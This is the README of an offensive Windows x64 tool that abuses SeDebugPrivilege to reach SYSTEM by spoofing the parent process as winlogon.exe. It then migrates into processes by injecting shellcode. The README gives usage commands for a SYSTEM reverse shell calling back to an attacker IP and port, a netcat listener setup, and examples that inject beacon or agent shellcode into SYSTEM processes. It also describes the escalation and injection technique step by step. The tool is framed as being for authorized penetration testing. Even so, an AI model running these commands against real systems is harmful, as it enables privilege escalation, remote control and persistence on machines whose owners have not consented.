# SeDebug-Migrate

Windows x64 C tool that abuses **SeDebugPrivilege** to obtain a **SYSTEM** context and performs
Meterpreter-style process migration via raw shellcode injection.
Built as a single cross-compilable file (`migrate.c`) using MinGW-w64.
> For authorized penetration testing and educational use only.
> Only run against machines you own or have explicit written permission to test.
---
 Features
- **SeDebugPrivilege → SYSTEM** via `PROC_THREAD_ATTRIBUTE_PARENT_PROCESS` (spoofed parent = `winlogon.exe`)
- **SYSTEM reverse shell** (`--reverse <ip:port>`): two-stage self-spawn — stage 2 runs as SYSTEM and connects back
- **SYSTEM console** (`--cmd`): spawn `cmd.exe` or an arbitrary command as SYSTEM in a new console window
- **Shellcode injection / migration**: `VirtualAllocEx + CreateRemoteThread` or `NtCreateSection` mapping, optional `--kill`
- **No Administrators membership required** — only `SeDebugPrivilege` must exist in the current token
- Works from a normal user shell if the account has been granted the "Debug programs" user right
---
 Requirements
- Windows x64 (tested on Windows Server 2019, 10.0.17763)
- `SeDebugPrivilege` present in the current process token
- MinGW-w64 for building:
    x86_64-w64-mingw32-gcc -O2 -Wno-cast-function-type -o migrate.exe migrate.c -lws2_32
---
Usage
  migrate.exe --reverse <ip:port> [--parent <name>]
      Spawn a SYSTEM reverse shell that connects back to <ip:port>.
      Start your listener first: rlwrap nc -lvnp <port>
  migrate.exe [--parent <name>] [--cmd "<command>"]
      Spawn cmd.exe (or <command>) as SYSTEM in a new console window.
      Default parent: winlogon.exe
  migrate.exe <pid|process_name> <shellcode.bin> [--section] [--kill]
      Inject raw shellcode into the target process (classic migrate).
      --section : use NtCreateSection / NtMapViewOfSection
      --kill    : terminate this process after successful injection
Options:
| Option | Description |
|---|---|
| --parent <name> | SYSTEM process used as spoofed parent (default winlogon.exe; fallbacks: services.exe, spoolsv.exe, lsass.exe) |
| --cmd "<command>" | Command line for new-console SYSTEM execution |
| --reverse <ip:port> | SYSTEM reverse shell callback address |
| --section | Section-mapping injection instead of VirtualAllocEx |
| --kill | Terminate the injector after successful injection |
| --help, -h | Show usage |
---
Examples
1. SYSTEM reverse shell
Start a listener on your attack box:
rlwrap nc -lvnp 4444
On the target, from a shell that has SeDebugPrivilege:
C:\Users\Public\migrate.exe --reverse 10.10.15.45:4444
Expected target output:
[+] SeDebugPrivilege enabled in current process token
[+] parent process: winlogon.exe (pid 540)
[+] SYSTEM stage launched: PID=2200 TID=2392
[*] reverse shell will connect to 10.10.15.45:4444
[*] start your listener:  rlwrap nc -lvnp 4444
Listener:
C:\Windows\System32> whoami
nt authority\system
C:\Windows\System32> whoami /priv
... SYSTEM privileges ...
2. One-shot SYSTEM command
migrate.exe --cmd "cmd.exe /c whoami /priv > C:\Users\Public\sys.txt"
type C:\Users\Public\sys.txt
Or spawn a SYSTEM cmd in a new console window (interactive desktop / RDP sessions only):
migrate.exe
migrate.exe --parent services.exe
3. Shellcode injection ("migrate")
migrate.exe winlogon.exe beacon.x64.bin --section
migrate.exe 1160 agent.x64.bin --section --kill
migrate.exe explorer.exe payload.bin
The injected code runs with the target process's token. Injecting into a SYSTEM process
(e.g. winlogon.exe, services.exe) yields a SYSTEM session.
---
How It Works
SYSTEM context (PPID spoofing)
1. Enables SeDebugPrivilege on its own token with AdjustTokenPrivileges.
2. Opens a SYSTEM process (default winlogon.exe) with PROCESS_CREATE_PROCESS.
3. Creates a child process with PROC_THREAD_ATTRIBUTE_PARENT_PROCESS pointing at that SYSTEM process.
   The child inherits the spoofed parent's process token — i.e. NT AUTHORITY\SYSTEM.
4. Because PROC_THREAD_ATTRIBUTE_PARENT_PROCESS makes the child inherit handles from the
   specified parent (winlogon), not from the caller, a SYSTEM child cannot inherit the caller's
   console/pipe handles. --reverse therefore spawns a second-stage copy of the binary
   (--stage2 <host> <port>) as SYSTEM; stage 2 connects back and executes commands.
Reverse shell command loop
Stage 2 reads commands line by line from the socket. Each command is executed with:
cmd.exe /d /s /c "<bat> > <tmp> 2>&1"
Output is read back from the temp file and sent over the socket. cd is handled internally;
exit / quit close the session.
Injection
- Default: VirtualAllocEx (RWX) → WriteProcessMemory → CreateRemoteThread
- --section: NtCreateSection (PAGE_EXECUTE_READWRITE, SEC_COMMIT) → local copy →
  remote NtMapViewOfSection → CreateRemoteThread
---
Notes / Limitations
- Local SYSTEM does not imply admin on remote hosts; lateral movement still requires
  credentials, hashes, tickets, or trust relationships.
- Protected / PPL processes (e.g. lsass.exe with RunAsPPL) cannot be opened even with SeDebug.
- Match architecture: x64 shellcode → 64-bit target; the tool warns on WOW64 mismatch.
- The reverse shell is command-by-command (fresh cmd /c per line): environment changes and
  set variables do not persist; fully interactive programs (e.g. password prompts) are not
  supported. Use --cmd for one-shot SYSTEM commands.
- Stock Windows Defender / EDR may flag or block this tool and its behavior. Use only in
  authorized lab environments.
---
Credits / References
- Microsoft Docs: UpdateProcThreadAttribute, PROC_THREAD_ATTRIBUTE_PARENT_PROCESS
- Prior SeDebugPrivilege PoCs:
  - Hunt3r0x/SeDebugPrivilege (winlogon parent-process spoofing)
  - xct/SeDebugAbuse (SeDebug shellcode injection)
  - bruno-1337/SeDebugPrivilege-Exploit (parent-process attribute)
- AdaptixC2 Extension-Kit (Injection-BOF) for section-mapping reference
---
